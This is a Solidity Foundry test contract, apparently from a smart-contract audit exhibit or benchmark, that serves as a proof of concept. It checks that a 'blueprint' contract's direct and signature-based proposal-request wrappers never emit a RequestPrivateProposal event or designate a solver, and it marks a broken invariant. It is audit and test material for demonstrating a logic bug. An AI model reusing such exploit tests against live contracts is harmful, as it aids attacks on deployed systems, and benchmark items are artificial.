// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import {Vm} from "forge-std/Vm.sol";

contract Exploit_273_L10_r4 is ExhibitHarness {
    bytes32 constant PRIVATE_PROPOSAL_TOPIC =
        keccak256("RequestPrivateProposal(bytes32,address,address,bytes32,string,string)");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("broken_invariant", 1);

        bytes32 pid1 = keccak256("proposal-direct-project");
        bytes32 pid2 = keccak256("proposal-sig-project");
        string memory b64 = "base64RecParam";
        string memory url = "https://example.com";

        // Direct wrapper: must not emit RequestPrivateProposal
        vm.recordLogs();
        blueprint.createProjectIDAndProposalRequest(pid1, b64, url);
        _assertNoPrivateProposal(vm.getRecordedLogs());

        // WithSig wrapper: must not emit RequestPrivateProposal either
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestProposalDigest(pid2, b64, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.recordLogs();
        blueprint.createProjectIDAndProposalRequestWithSig(pid2, b64, url, sig);
        _assertNoPrivateProposal(vm.getRecordedLogs());

        // No solver was designated: proposedSolverAddr remains dummyAddress
        (address solver,,) = blueprint.getProjectInfo(pid1);
        require(solver == address(0), "solver was designated");
    }

    function _assertNoPrivateProposal(Vm.Log[] memory logs) private pure {
        for (uint256 i = 0; i < logs.length; i++) {
            require(logs[i].topics[0] != PRIVATE_PROPOSAL_TOPIC, "RequestPrivateProposal emitted");
        }
    }
}
